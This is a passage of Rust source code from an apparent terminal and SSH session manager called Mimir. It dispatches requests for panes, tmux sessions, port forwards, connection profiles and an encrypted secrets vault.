                if let Some(handle) = self.forget_pane(pane) {
                    handle.close(Closing::Leave, reply);
                }
                return;
            }
            Request::Input { pane, bytes } => {
                // What answers a question of Claude Code ends the wait of
                // the pane for it, once the pane has taken it.
                let reply = self.answer_watched(pane, &bytes, stamp, reply);
                (
                    pane,
                    Command::Input {
                        bytes,
                        stamp,
                        reply,
                    },
                )
            }
            Request::Paste {
                pane,
                text,
                confirmed,
            } => {
                if text.len() > MAX_PASTE {
                    let _ = reply.send(error(
                        ErrorCode::Invalid,
                        format!("pasted text is longer than {MAX_PASTE} bytes"),
                    ));
                    return;
                }
                (
                    pane,
                    Command::Paste {
                        text,
                        confirmed,
                        marked_only: false,
                        stamp,
                        reply,
                    },
                )
            }
            Request::PasteAsText { pane, text } => {
                if text.len() > MAX_PASTE {
                    let _ = reply.send(error(
                        ErrorCode::Invalid,
                        format!("pasted text is longer than {MAX_PASTE} bytes"),
                    ));
                    return;
                }
                (
                    pane,
                    Command::Paste {
                        text,
                        confirmed: false,
                        marked_only: true,
                        stamp,
                        reply,
                    },
                )
            }
            Request::Resize {
                pane,
                columns,
                rows,
                cell_width,
                cell_height,
            } => {
                if let Err(response) = check_size(columns, rows) {
                    let _ = reply.send(response);
                    return;
                }
                (
                    pane,
                    Command::Resize {
                        size: PtySize { columns, rows },
                        cell_size: (cell_width, cell_height),
                        reply,
                    },
                )
            }
            Request::ReadPane {
                pane,
                scope,
                lines,
                since,
            } => (
                pane,
                Command::Read {
                    scope,
                    lines,
                    since,
                    reply,
                },
            ),
            Request::ListSessions {} => {
                // Asking the host takes a moment; the core does not wait.
                let host = Arc::clone(&self.host);
                tokio::spawn(async move {
                    let sessions = host.sessions().await;
                    let _ = reply.send(Response::Sessions { sessions });
                });
                return;
            }
            Request::ListSessionsWithoutPane {} => {
                // Which sessions panes show is known now; the host is asked
                // away from the core. A session whose pane opens meanwhile
                // is the asker's to leave out: it knows its panes.
                let shown: HashSet<String> = self.sessions.values().cloned().collect();
                let host = Arc::clone(&self.host);
                tokio::spawn(async move {
                    let sessions = host
                        .sessions()
                        .await
                        .into_iter()
                        .filter(|name| pane_session_number(name).is_some() && !shown.contains(name))
                        .collect();
                    let _ = reply.send(Response::Sessions { sessions });
                });
                return;
            }
            Request::DescribeSessionsWithoutPane {} => {
                // The same sessions, described as those of a host are; for
                // the sidebar alone.
                let shown: HashSet<String> = self.sessions.values().cloned().collect();
                let host = Arc::clone(&self.host);
                tokio::spawn(async move {
                    let sessions = sessions_on_host::describe_here(host.as_ref(), &shown).await;
                    let _ = reply.send(Response::SessionsOnHostDescribed {
                        connected: true,
                        sessions,
                    });
                });
                return;
            }
            Request::SessionDirectories {} => {
                // The panes of this machine in a session: their sessions
                // are known now, the host is asked away from the core.
                let mut asked: Vec<(PaneId, String)> = self
                    .sessions
                    .iter()
                    .filter(|(pane, _)| !self.pane_hosts.contains_key(*pane))
                    .map(|(pane, session)| (*pane, session.clone()))
                    .collect();
                asked.sort_by(|a, b| a.1.cmp(&b.1));
                let host = Arc::clone(&self.host);
                tokio::spawn(async move {
                    let directories = session_directories(host.as_ref(), asked).await;
                    let _ = reply.send(Response::SessionDirectories { directories });
                });
                return;
            }
            Request::SessionMade { pane } => {
                // The session and its host are known now; the host is asked
                // away from the core.
                if !self.panes.contains_key(&pane) {
                    let _ = reply.send(unknown(pane));
                    return;
                }
                let session = self
                    .sessions
                    .get(&pane)
                    .or_else(|| self.remote_sessions.get(&pane))
                    .cloned();
                let host: Arc<dyn Host> = match self.pane_hosts.get(&pane) {
                    Some(host) => host.clone(),
                    None => Arc::clone(&self.host),
                };
                tokio::spawn(async move {
                    let created = match &session {
                        Some(session) => session_made(host.as_ref(), session).await,
                        None => None,
                    };
                    let _ = reply.send(Response::SessionMade { session, created });
                });
                return;
            }
            Request::EndSession { session } => {
                // Only a session of Mimir's making, never one of the user's
                // on the same server, and never one that a pane shows: that
                // one is ended by closing its pane, with the question first.
                if pane_session_number(&session).is_none() {
                    let _ = reply.send(error(
                        ErrorCode::Invalid,
                        "this is no session of Mimir's making on this machine",
                    ));
                    return;
                }
                if self.sessions.values().any(|shown| *shown == session) {
                    let _ = reply.send(error(
                        ErrorCode::Invalid,
                        "a pane shows this session; nothing was ended",
                    ));
                    return;
                }
                let host = Arc::clone(&self.host);
                // Asked now: what a pane notes of the name after this
                // moment is none of the session that ends.
                let isolated = self.isolated_panes.clone();
                let ending = closed::Ended::new(isolated, Arc::clone(&host), None, session.clone());
                tokio::spawn(async move {
                    let ended = match host.end_session_heard(&session).await {
                        Ok(heard) => {
                            // Only where tmux itself said that it ended a
                            // session of that name can its marks retire: a
                            // kill that found none ended nothing.
                            if heard {
                                ending.over().await;
                            }
                            Response::Done
                        }
                        Err(failure) => error(ErrorCode::Unavailable, failure.to_string()),
                    };
                    let _ = reply.send(ended);
                });
                return;
            }
            Request::Host {} => {
                let host = Arc::clone(&self.host);
                // Hooks reach the core only while it serves their socket.
                let served = self.hook_socket.is_some();
                tokio::spawn(async move {
                    let can = host.capabilities().await;
                    let _ = reply.send(Response::Host {
                        name: host.name(),
                        capabilities: HostCapabilities {
                            resume: can.resume,
                            hooks: can.hooks && served,
                            read_files: can.read_files,
                            upload: can.upload,
                            run: can.run,
                        },
                    });
                });
                return;
            }
            Request::ListHostSessions {} => {
                let remembered = self.host_sessions.clone();
                answer_later(reply, move || Response::HostSessions {
                    sessions: remembered.list(),
                });
                return;
            }
            Request::ListSessionsOnHost { profile } => {
                // Only a host that a pane of this run has reached can be
                // asked: the core makes no connection behind the user.
                let host = self
                    .ssh_hosts
                    .get(&profile)
                    .map(|(_, host)| Arc::clone(host));
                // One whose pane the user isolated, in another window too,
                // is not there for a client.
                let hiding = stamp.is_client().then(|| self.host_sessions.clone());
                tokio::spawn(async move {
                    let listed = match host {
                        Some(host) if host.connected().await => {
                            let mut sessions: Vec<String> = host
                                .sessions()
                                .await
                                .into_iter()
                                .filter(|name| host_sessions::belongs(&profile, name))
                                .collect();
                            if let Some(hiding) = hiding {
                                let isolated =
                                    tokio::task::spawn_blocking(move || hiding.isolated()).await;
                                match isolated {
                                    Ok(Some(isolated)) => {
                                        sessions.retain(|name| !isolated.contains(name));
                                    }
                                    _ => sessions.clear(),
                                }
                            }
                            Response::SessionsOnHost {
                                connected: true,
                                sessions,
                            }
                        }
                        _ => Response::SessionsOnHost {
                            connected: false,
                            sessions: Vec::new(),
                        },
                    };
                    let _ = reply.send(listed);
                });
                return;
            }
            Request::DescribeSessionsOnHost { profile } => {
                // As `ListSessionsOnHost`: only over the connection that
                // stands, and only for the window. No tool of the control
                // interface leads here.
                let host = self
                    .ssh_hosts
                    .get(&profile)
                    .map(|(_, host)| Arc::clone(host));
                tokio::spawn(async move {
                    let described = match host {
                        Some(host) if host.connected().await => Response::SessionsOnHostDescribed {
                            connected: true,
                            sessions: sessions_on_host::describe(&*host, &profile).await,
                        },
                        _ => Response::SessionsOnHostDescribed {
                            connected: false,
                            sessions: Vec::new(),
                        },
                    };
                    let _ = reply.send(described);
                });
                return;
            }
            Request::AgentSessions { profile } => {
                self.agent_sessions(profile, stamp, reply);
                return;
            }
            Request::IsolatedPaneRecords {} => {
                self.isolated_pane_records(stamp, reply);
                return;
            }
            Request::TypeResume {
                pane,
                project,
                session,
                expected,
            } => {
                self.type_resume(pane, (project, session), expected, stamp, reply);
                return;
            }
            Request::HostConnected { profile } => {
                // Only the socket of the connection is looked at, not the
                // connection or the host: `ssh -O check` would start the
                // while of the connection anew, so a connection nobody
                // uses ends after its while as it would without the
                // question.
                let host = self
                    .ssh_hosts
                    .get(&profile)
                    .map(|(_, host)| Arc::clone(host));
                tokio::spawn(async move {
                    let connected = match host {
                        Some(host) => host.seems_connected(),
                        None => false,
                    };
                    let _ = reply.send(Response::HostConnection { connected });
                });
                return;
            }
            Request::EndHostSession { profile, session } => {
                if !host_sessions::belongs(&profile, &session) {
                    let _ = reply.send(error(
                        ErrorCode::Invalid,
                        "this is no session of this profile",
                    ));
                    return;
                }
                let host = self
                    .ssh_hosts
                    .get(&profile)
                    .map(|(_, host)| Arc::clone(host));
                let remembered = self.host_sessions.clone();
                let isolated = self.isolated_panes.clone();
                let for_client = stamp.is_client();
                tokio::spawn(async move {
                    if for_client {
                        let (hiding, name) = (remembered.clone(), session.clone());
                        let hidden = tokio::task::spawn_blocking(move || hiding.hides(&name));
                        if hidden.await.unwrap_or(true) {
                            let _ = reply.send(error(
                                ErrorCode::Invalid,
                                "this is no session of this profile",
                            ));
                            return;
                        }
                    }
                    let ended = match host {
                        Some(host) if host.connected().await => {
                            // Asked now, before the end is carried out.
                            let asked = Arc::clone(&host) as Arc<dyn Host>;
                            let (gone, of) = (session.clone(), Some(profile));
                            let ending = closed::Ended::new(isolated, asked, of, gone);
                            match host.end_session_heard(&session).await {
                                Ok(heard) => {
                                    on_disk(move || remembered.forget(&session)).await;
                                    // Only where tmux there said that it
                                    // ended a session of that name can its
                                    // marks retire.
                                    if heard {
                                        ending.over().await;
                                    }
                                    Response::Done
                                }
                                Err(failure) => error(ErrorCode::Unavailable, failure.to_string()),
                            }
                        }
                        _ => error(
                            ErrorCode::Unavailable,
                            "there is no connection to the host of this profile",
                        ),
                    };
                    let _ = reply.send(ended);
                });
                return;
            }
            Request::ListForwards {} => {
                // Only hosts a pane of this run has reached; each says which
                // of its forwards still stand.
                let hosts: Vec<Arc<SshHost>> = self
                    .ssh_hosts
                    .values()
                    .map(|(_, host)| Arc::clone(host))
                    .collect();
                tokio::spawn(async move {
                    let mut forwards = Vec::new();
                    for host in hosts {
                        forwards.extend(host.forwards().await);
                    }
                    forwards.sort_by(|a, b| {
                        (&a.profile, a.local_port).cmp(&(&b.profile, b.local_port))
                    });
                    let _ = reply.send(Response::Forwards { forwards });
                });
                return;
            }
            Request::AddForward { forward } => {
                let refused = |problem| Response::ForwardRefused { problem };
                if let Some(problem) = forward_problem(&forward) {
                    let _ = reply.send(refused(problem));
                    return;
                }
                // Only over a connection a pane has made: the core makes
                // none behind the user, and asks nobody for a password.
                let Some(host) = self
                    .ssh_hosts
                    .get(&forward.profile)
                    .map(|(_, host)| Arc::clone(host))
                else {
                    let _ = reply.send(refused(ForwardProblem::NotConnected));
                    return;
                };
                // A port here is forwarded once, whichever profile has it.
                let others: Vec<Arc<SshHost>> = self
                    .ssh_hosts
                    .iter()
                    .filter(|(id, _)| **id != forward.profile)
                    .map(|(_, (_, host))| Arc::clone(host))
                    .collect();
                tokio::spawn(async move {
                    for other in &others {
                        let taken = other
                            .forwards()
                            .await
                            .iter()
                            .any(|known| known.local_port == forward.local_port);
                        if taken {
                            let _ = reply.send(refused(ForwardProblem::PortTaken));
                            return;
                        }
                    }
                    let answer = match host.add_forward(&forward).await {
                        Ok(()) => Response::Done,
                        Err(problem) => refused(problem),
                    };
                    let _ = reply.send(answer);
                });
                return;
            }
            Request::RemoveForward {
                profile,
                local_port,
            } => {
                let Some(host) = self
                    .ssh_hosts
                    .get(&profile)
                    .map(|(_, host)| Arc::clone(host))
                else {
                    let _ = reply.send(Response::ForwardRefused {
                        problem: ForwardProblem::NotForwarded,
                    });
                    return;
                };
                tokio::spawn(async move {
                    let answer = match host.remove_forward(local_port).await {
                        Ok(()) => Response::Done,
                        Err(problem) => Response::ForwardRefused { problem },
                    };
                    let _ = reply.send(answer);
                });
                return;
            }
            Request::OpenSshPane {
                profile,
                session,
                columns,
                rows,
                for_client,
                isolated,
            } => {
                let way = if for_client {
                    // No client opens an isolated pane.
                    Way::ForClient
                } else if isolated {
                    Way::IsolatedPane
                } else {
                    Way::Pane
                };
                self.open_ssh_pane(profile, session, columns, rows, way, None, reply);
                return;
            }
            // `docs/SPEC.md`, "Verbindung testen": the same way as a pane,
            // and only its first step.
            Request::TestSshProfile {
                profile,
                columns,
                rows,
            } => {
                self.open_ssh_pane(profile, None, columns, rows, Way::Test, None, reply);
                return;
            }
            // The user's answer in the window to the question about the
            // other keys of the settings: a new pane of the same profile
            // logs in this way, this one time. Only for a pane on a host
            // whose profile logs in with a chosen key.
            Request::AnswerOtherKeys {
                pane,
                answer,
                test,
                columns,
                rows,
            } => {
                let Some(host) = self
                    .pane_hosts
                    .get(&pane)
                    .filter(|host| host.asks_about_keys())
                else {
                    let _ = reply.send(error(
                        ErrorCode::Invalid,
                        "this pane asked nothing about other keys",
                    ));
                    return;
                };
                let profile = host.profile_id().to_owned();
                let way = if test { Way::Test } else { Way::Pane };
                self.open_ssh_pane(profile, None, columns, rows, way, Some(answer), reply);
                return;
            }
            // The user's yes in the window to the way a pane asked about:
            // to that way alone. The profile is read again, and another
            // way, or another file of known hosts, is asked about anew. The
            // yes is written into the log first; without that entry it is
            // none, and nothing connects (finding Q8 of the sixth review).
            Request::ConnectUnconfirmed {
                pane,
                test,
                columns,
                rows,
            } => {
                let Some(question) = self.way_questions.remove(&pane) else {
                    let _ = reply.send(error(
                        ErrorCode::Invalid,
                        "this pane asked nothing about where its profile leads",
                    ));
                    return;
                };
                let Some(log) = self.way_log() else {
                    let _ = reply.send(no_way_log());
                    return;
                };
                let back = self.back.clone();
                let seals = self.profiles.seals().clone();
                // Where the text of the file is kept for the next question.
                let texts = self.sources.named(None).ok();
                tokio::spawn(async move {
                    let (profile, shown) = (question.profile.clone(), question.shown.clone());
                    // Where the question was about the file with the shell
                    // settings, the yes is one to what stands in it: it is
                    // sealed as it was looked at then.
                    let own_shell = question
                        .asks_about_shell
                        .then(|| question.asked.own_shell.clone());
                    let written = tokio::task::spawn_blocking(move || {
                        log.record_way(crate::hook_server::now_ms(), &profile, &shown)?;
                        if let Some(Some(seen)) = own_shell {
                            // The text the yes was said to is kept beside
                            // its seal: the next question about this file
                            // shows what changed since.
                            if let (true, Some(texts)) = (seen.seal(&seals, &profile), &texts) {
                                seen.keep_text(&**texts, &profile);
                            }
                        }
                        Ok::<(), crate::audit::AuditError>(())
                    });
                    if !matches!(written.await, Ok(Ok(()))) {
                        let _ = reply.send(no_way_log());
                        return;
                    }
                    if let Some(back) = back.upgrade() {
                        let _ = back
                            .send(Envelope::WayConfirmed {
                                question: Box::new(question),
                                test,
                                columns,
                                rows,
                                reply,
                            })
                            .await;
                    }
                });
                return;
            }
            Request::ListProfiles {} => {
                let profiles = self.profiles.clone();
                answer_later(reply, move || profiles.list_for_window());
                return;
            }
            save @ (Request::SaveProfile { .. } | Request::SaveProfileForm { .. }) => {
                let (profile, opened) = match save {
                    Request::SaveProfile { profile } => (profile, None),
                    Request::SaveProfileForm { profile, opened } => (profile, Some(opened)),
                    // Nothing else comes here.
                    _ => return,
                };
                // Whoever switches the search for agents off for a host
                // means from now on, not from the next pane on. (Also if
                // the profile is refused: then the host is not asked,
                // which is the safe side of a wish that is not clear.)
                // A server never looks for agents (`docs/SPEC.md`, "Wofür ein
                // Profil ist").
                if !profile.looks_for_agents() && self.ssh_hosts.contains_key(&profile.id) {
                    self.agents_unwanted.insert(profile.id.clone());
                }
                let host = self
                    .ssh_hosts
                    .get(&profile.id)
                    .map(|(_, host)| Arc::clone(host));
                // The same for the hooks of the host: off at once, and
                // what was forwarded ends. On only once the profile is
                // saved: then the socket is forwarded if the connection
                // stands, and otherwise on the next connect.
                if let Some(host) = host.as_ref().filter(|_| !profile.reports_hooks()) {
                    stop_hooks(host);
                }
                // No connection of this run to switch off: whether hooks stay
                // on the host is then said with the save.
                let unseen = host
                    .is_none()
                    .then(|| self.hooks_left(KnownThere::NotKnown));
                let profiles = self.profiles.clone();
                let home = self.options.home.clone();
                let sources = self.sources.clone();
                tokio::spawn(async move {
                    // The host that is connected gets what a use of the
                    // profile reads, never the entry as it was saved: a
                    // save beside a change by hand is not sealed, and what
                    // it carries counts for nothing here either.
                    let (saved, used) = tokio::task::spawn_blocking(move || {
                        let before = profiles
                            .get(&profile.id)
                            .ok()
                            .map(crate::profiles::ProfileUse::into_profile);
                        // The host of the profile where it is another
                        // login than before, and a jump host that is new at
                        // its place or another host there, never find the
                        // secret that was kept for the one before: where
                        // that cannot be made sure, nothing is saved
                        // (`crate::hop_secrets`).
                        // Asked only of a profile that would be saved, in the
                        // one turn with the save: a form that is too old costs
                        // no secret.
                        let clear = || {
                            if crate::ssh_profile::check(&profile).is_err() {
                                return None;
                            }
                            let cleared = sources_to_clear(&profiles, &sources, &profile.id);
                            let left = crate::hop_secrets::clear_for_changed_hops(
                                &cleared,
                                before.as_ref(),
                                &profile,
                            )
                            .err()?;
                            Some(error(
                                ErrorCode::StoredSecretLeft,
                                format!(
                                    "the profile was not saved: the secret kept for the login \
                                     that stood there before could not be removed or asked \
                                     about ({left:?})"
                                ),
                            ))
                        };
                        let saved = profiles.save_from_window(&profile, opened.as_deref(), clear);
                        // A jump host that is gone takes its secret along,
                        // before the window hears of the save: what it
                        // keeps next is that of a hop the profile has.
                        if let Response::ProfileSaved { profile } = &saved {
                            for source in sources_to_clear(&profiles, &sources, &profile.id)
                                .into_iter()
                                .flatten()
                            {
                                crate::hop_secrets::forget_gone_hops(&*source, profile);
                            }
                            if let (Some(hooks), Some(before)) = (&unseen, &before) {
                                profiles.hooks_switched_off(before, profile, hooks);
                            }
                        }
                        let used = match &saved {
                            Response::ProfileSaved { profile } => Some(
                                profiles
                                    .get(&profile.id)
                                    .map(crate::profiles::ProfileUse::into_profile)
                                    .unwrap_or_else(|_| {
                                        crate::profiles::restricted((**profile).clone())
                                    }),
                            ),
                            _ => None,
                        };
                        // The file with the shell settings the user named.
                        if let Some(now) = &used {
                            let seals = profiles.seals();
                            let texts = sources.named(None).ok();
                            crate::own_shell::after_save_keeping(
                                seals,
                                texts.as_deref(),
                                home.as_deref(),
                                before.as_ref(),
                                now,
                            );
                        }
                        (saved, used)
                    })
                    .await
                    .unwrap_or_else(|_| {
                        let failed = error(
                            ErrorCode::Unavailable,
                            "the work on the stored data did not finish",
                        );
                        (failed, None)
                    });
                    if let (Some(profile), Some(host)) = (used, host) {
                        // Whether the hooks also check is what the next
                        // plan writes and what the window is told.
                        host.switch_check(profile.hooks_check);
                        host.switch_agents(profile.agents);
                        host.switch_mode(profile.hooks_mode, profile.bar_set.clone());
                        host.switch_record(profile.records());
                        if profile.hooks && !host.hooks_wanted() {
                            host.switch_hooks(true);
                            tokio::spawn(async move {
                                host.start_hooks().await;
                            });
                        }
                    }
                    let _ = reply.send(saved);
                });
                return;
            }
            Request::DeleteProfile { id } => {
                // A profile that goes leaves no wish behind.
                if self.ssh_hosts.contains_key(&id) {
                    self.agents_unwanted.insert(id.clone());
                }
                // Nor a socket for its hooks, nor a port forward: nothing
                // listens here for a profile the user can no longer see.
                // Whether Mimir's hooks stay on the host is said with the
                // deletion and not with this stop, once for both
                // (`crate::hooks_left`).
                let mut known = KnownThere::NotKnown;
                if let Some((_, host)) = self.ssh_hosts.get(&id) {
                    known = host.known_there();
                    end_hooks(host);
                    end_forwards(host);
                }
                let hooks = self.hooks_left(known);
                let profiles = self.profiles.clone();
                let sources = self.sources.clone();
                let last_ways = self.last_ways.clone();
                answer_later(reply, move || {
                    // The sources of its secrets, read while it is there.
                    let named = sources_to_clear(&profiles, &sources, &id);
                    let deleted = profiles.delete(&id, &hooks);
                    // A profile that goes takes its secrets along: nothing
                    // of it is left to be found later.
                    if matches!(deleted, Response::Done) {
                        last_ways.forget(&id);
                        profiles.seals().dropped(crate::own_shell::KIND, &id);
                        if let Ok(texts) = sources.named(None) {
                            crate::own_shell::forget_text(&*texts, &id);
                        }
                        for source in named.into_iter().flatten() {
                            crate::hop_secrets::forget_all(&*source, &id);
                        }
                    }
                    deleted
                });
                return;
            }
            Request::Vault {} => {
                let (vault, seen) = (self.vault.clone(), self.vault_seen.clone());
                answer_later(reply, move || vault_state(vault.as_deref(), &seen));
                return;
            }
            Request::SetUpVault { master } => {
                let (vault, record) = (self.vault.clone(), self.record_store.clone());
                let core_log = self.core_log.clone();
                let (seen, markers) = (self.vault_seen.clone(), self.vault_markers.clone());
                let (seals, store) = (self.profiles.seals().clone(), self.data_store.clone());
                let auto_lock = Arc::clone(&self.auto_lock);
                let record_local = Arc::clone(&self.record_local);
                let memory = self.memory.clone();
                answer_later(reply, move || {
                    // Never a new vault silently over a missing one: only
                    // after the user said in the window that it is gone
                    // (finding H5).
                    if vault_missing(vault.as_deref(), &seen) {
                        return error(ErrorCode::Invalid, MISSING_NOT_SET_UP);
                    }
                    // A vault set up is open: not in a memory that is not
                    // protected, unless the user chose so for this run.
                    if let Err(refused) = memory.lets_open() {
                        return refused;
                    }
                    let answer =
                        with_vault(
                            vault.as_deref(),
                            |vault| Ok(vault.set_up(&secret(&master))?),
                        );
                    // What the end of the vault before had to leave
                    // (`Seals::vault_ended_with`) says nothing of this one.
                    if answer == Response::Done {
                        let _ = markers.remove();
                    }
                    let answer = vault_changes::told(&core_log, VaultChange::SetUp, answer);
                    let log = core_log.log();
                    markers_after_opening(&markers, vault.as_deref());
                    record_after_opening(record.as_deref(), vault.as_deref(), log.as_deref());
                    auto_lock_after_opening(store.as_deref(), &seals, &auto_lock);
                    record_local.after_opening(store.as_deref(), &seals);
                    answer
                });
                return;
            }
            Request::UnlockVault { master } => {
                let (vault, record) = (self.vault.clone(), self.record_store.clone());
                let (seals, core_log) = (self.profiles.seals().clone(), self.core_log.clone());
                let markers = self.vault_markers.clone();
                let (store, auto_lock) = (self.data_store.clone(), Arc::clone(&self.auto_lock));
                let record_local = Arc::clone(&self.record_local);
                let memory = self.memory.clone();
                answer_later(reply, move || {
                    // Before the master password becomes a key.
                    if let Err(refused) = memory.lets_open() {
                        return refused;
                    }
                    let unlock = || {
                        with_vault(
                            vault.as_deref(),
                            |vault| Ok(vault.unlock(&secret(&master))?),
                        )
                    };
                    let change = VaultChange::OpenedByMaster;
                    let answer = vault_changes::opened(&core_log, vault.as_deref(), change, unlock);
                    let log = core_log.log();
                    markers_after_opening(&markers, vault.as_deref());
                    record_after_opening(record.as_deref(), vault.as_deref(), log.as_deref());
                    seals_after_opening(&seals, log.as_deref());
                    keep_ends(vault.as_ref(), record.as_deref(), log.as_deref());
                    auto_lock_after_opening(store.as_deref(), &seals, &auto_lock);
                    record_local.after_opening(store.as_deref(), &seals);
                    answer
                });
                return;
            }
            Request::LockVault {} => {
                // At once, on the core's own task: nothing is handed out of
                // the vault after this request came, whatever waits behind
                // it.
                let mut was_open = false;
                if let Some(vault) = self.vault.clone() {
                    was_open = vault.is_open();
                    self.lock_vault(&vault, VaultLockReason::Asked);
                }
                let (vault, core_log) = (self.vault.clone(), self.core_log.clone());
                answer_later(reply, move || {
                    // After the lock, which waits for no log.
                    if was_open {
                        vault_changes::happened(&core_log, VaultChange::LockedAsked);
                    }
                    with_vault(vault.as_deref(), |_| Ok(()))
                });
                return;
            }
            Request::VaultLocking {} => {
                let (vault, auto_lock) = (self.vault.clone(), Arc::clone(&self.auto_lock));
                let (watch, memory) = (self.watch(), self.memory.clone());
                answer_later(reply, move || {
                    let setting = *auto_lock
                        .lock()
                        .unwrap_or_else(|poisoned| poisoned.into_inner());
                    locking_of(vault.as_deref(), setting, watch, memory.view())
                });
                return;
            }
            Request::OpenVaultUnprotected {} => {
                let (vault, auto_lock) = (self.vault.clone(), Arc::clone(&self.auto_lock));
                let (watch, memory) = (self.watch(), self.memory.clone());
                let log = self.core_log.log();
                answer_later(reply, move || {
                    if let Err(refused) = memory.open_anyway(log.as_deref()) {
                        return refused;
                    }
                    let setting = *auto_lock
                        .lock()
                        .unwrap_or_else(|poisoned| poisoned.into_inner());
                    locking_of(vault.as_deref(), setting, watch, memory.view())
                });
                return;
            }
            Request::StartSealsAnew { proof } => {
                let (vault, key) = (self.vault.clone(), self.key.clone());
                let (seals, core_log) = (self.profiles.seals().clone(), self.core_log.clone());
                let memory = self.memory.clone();
                answer_later(reply, move || {
                    let (vault, key) = (vault.as_deref(), key.as_deref());
                    let log = core_log.log();
                    let log = log.as_deref();
                    let done = start_seals_anew(&memory, vault, key, &seals, log, &proof);
                    vault_changes::key_tried(&core_log, is_key_proof(&proof), either(done))
                });
                return;
            }
            Request::MakeRecordKeyAnew { proof } => {
                let (vault, key) = (self.vault.clone(), self.key.clone());
                let (record, log) = (self.record_store.clone(), self.core_log.log());
                let memory = self.memory.clone();
                answer_later(reply, move || {
                    let (vault, key) = (vault.as_deref(), key.as_deref());
                    let (record, log) = (record.as_deref(), log.as_deref());
                    either(make_record_key_anew(
                        &memory, vault, key, record, log, &proof,
                    ))
                });
                return;
            }
            Request::SetVaultAutoLock { auto_lock: choice } => {
                let (vault, auto_lock) = (self.vault.clone(), Arc::clone(&self.auto_lock));
                let (store, log) = (self.data_store.clone(), self.core_log.log());
                let seals = self.profiles.seals().clone();
                let (watch, memory) = (self.watch(), self.memory.clone());
                answer_later(reply, move || {
                    use crate::vault_lock::NotChosen;
                    let Some(store) = store else {
                        return no_data();
                    };
                    let known = *auto_lock
                        .lock()
                        .unwrap_or_else(|poisoned| poisoned.into_inner());
                    let not_chosen = |why: NotChosen| {
                        let message = match why {
                            // The shorter time holds here from now on as well.
                            NotChosen::ShorterElsewhere(now) => {
                                *auto_lock
                                    .lock()
                                    .unwrap_or_else(|poisoned| poisoned.into_inner()) = now;
                                "another window chose a shorter time meanwhile, and that holds \
                                 here now: choose once more"
                            }
                            NotChosen::NotAlone => {
                                "another program holds the data just now: choose once more"
                            }
                            NotChosen::NotKept(_) => {
                                "the setting could not be kept: nothing was changed"
                            }
                        };
                        error(ErrorCode::Unavailable, message)
                    };
                    // In the log first, as every change of how the vault
                    // is guarded; without that entry nothing changes.
                    let changed = UsersChange::VaultAutoLockChanged;
                    after_its_entry(log.as_deref(), changed, VAULT_NOT_LOGGED, || {
                        crate::vault_lock::choose_auto_lock(&store, &seals, known, choice)
                            .map_err(not_chosen)
                    })
                    .map(|()| {
                        // The user's word in the window: it holds for
                        // this run, sealed now or at the next opening.
                        let setting = crate::vault_lock::AutoLockSetting::chosen_in_window(choice);
                        *auto_lock
                            .lock()
                            .unwrap_or_else(|poisoned| poisoned.into_inner()) = setting;
                        locking_of(vault.as_deref(), setting, watch, memory.view())
                    })
                    .unwrap_or_else(|refused| refused)
                });
                return;
            }
            Request::StoreSecret {
                profile,
                slot,
                secret: typed,
            } => {
                let profiles = self.profiles.clone();
                let (vault, sources) = (self.vault.clone(), self.sources.clone());
                let core_log = self.core_log.clone();
                answer_later(reply, move || {
                    // What goes into the keyring is no change of the vault.
                    let mut stored = false;
                    let answer = with_vault(vault.as_deref(), |_| {
                        // A secret belongs to a profile that is there, and
                        // goes to the source it names and to no other.
                        let found = profiles.get(&profile).map_err(|_| NoSuchProfile)?;
                        let name = secret_of(&profile, slot).ok_or(NoSuchProfile)?;
                        let source = sources.named(found.profile().secret_source.as_deref())?;
                        // What it is for, in a few words, for a source
                        // that shows its entries elsewhere (the keyring).
                        let described = described_secret(&found.profile().name, slot);
                        source.put_described(&name, &secret(&typed), &described)?;
                        stored = source.name() == crate::secrets::VAULT;
                        Ok(())
                    });
                    if stored {
                        let change = VaultChange::SecretStored;
                        vault_changes::happened_to_secret(&core_log, change, &profile);
                    }
                    answer
                });
                return;
            }
            Request::ForgetSecret { profile, slot } => {
                let profiles = self.profiles.clone();
                let (vault, sources) = (self.vault.clone(), self.sources.clone());
                let core_log = self.core_log.clone();
                answer_later(reply, move || {
                    // Whether one went out of the vault, also where another
                    // source failed.
                    let mut forgotten = false;
                    let answer = with_vault(vault.as_deref(), |_| {
                        let name = secret_of(&profile, slot).ok_or(NoSuchProfile)?;
                        // The source the profile names; that of a profile
                        // that is gone is the local one.
                        // Of one whose seal does not count, every source is
                        // cleared, and any that fails is said.
                        let mut failed = None;
                        for source in sources_to_clear(&profiles, &sources, &profile) {
                            let gone = source
                                .and_then(|source| Ok((source.name(), source.delete(&name)?)));
                            match gone {
                                Ok((from, was_there)) => {
                                    forgotten |= was_there && from == crate::secrets::VAULT;
                                }
                                Err(failure) => {
                                    failed.get_or_insert(failure);
                                }
                            }
                        }
                        match failed {
                            Some(failure) => Err(failure.into()),
                            None => Ok(()),
                        }
                    });
                    if forgotten {
                        let change = VaultChange::SecretForgotten;
                        vault_changes::happened_to_secret(&core_log, change, &profile);
                    }
                    answer
                });
                return;
            }
            Request::SecretSources {} => {
                // Whether a keyring answers is asked of the session bus:
                // away from this task.
                let sources = self.sources.clone();
                answer_later(reply, move || Response::SecretSources {
                    sources: sources.names(),
                });
                return;
            }
            Request::KeyringEntries {} => {
                let sources = self.sources.clone();
                answer_later(reply, move || keyring_entries(&sources));
                return;
            }
            // Managing the vault. None of this is done on the core's own
            // task: a master password takes a second to become a key, and
            // a hardware key waits for a finger for up to half a minute.
            Request::VaultWays {} => {
                let vault = self.vault.clone();
                answer_later(reply, move || match vault.as_deref() {
                    Some(vault) => vault_ways(vault),
                    None => no_vault(),
                });
                return;
            }
            Request::HardwareKey {} => {
                let key = self.key.clone();
                answer_later(reply, move || Response::HardwareKey {
                    status: key_status(key.as_deref()),
                });
                return;
            }
            Request::UnlockVaultWithKey {
                way,
                pin,
                confirmed,
            } => {
                let (vault, key) = (self.vault.clone(), self.key.clone());
                let record = self.record_store.clone();
                let (seals, core_log) = (self.profiles.seals().clone(), self.core_log.clone());
                let markers = self.vault_markers.clone();
                let (store, auto_lock) = (self.data_store.clone(), Arc::clone(&self.auto_lock));
                let record_local = Arc::clone(&self.record_local);
                let memory = self.memory.clone();
                answer_later(reply, move || {
                    // Before the key is asked: no touch for a vault that
                    // would not open.
                    if let Err(refused) = memory.lets_open() {
                        return refused;
                    }
                    let of_the_run = vault.clone();
                    let (vault, key) = (vault.as_deref(), key.as_deref());
                    let unlock = || either(unlock_with_key(vault, key, &way, &pin, confirmed));
                    let change = VaultChange::OpenedByKey;
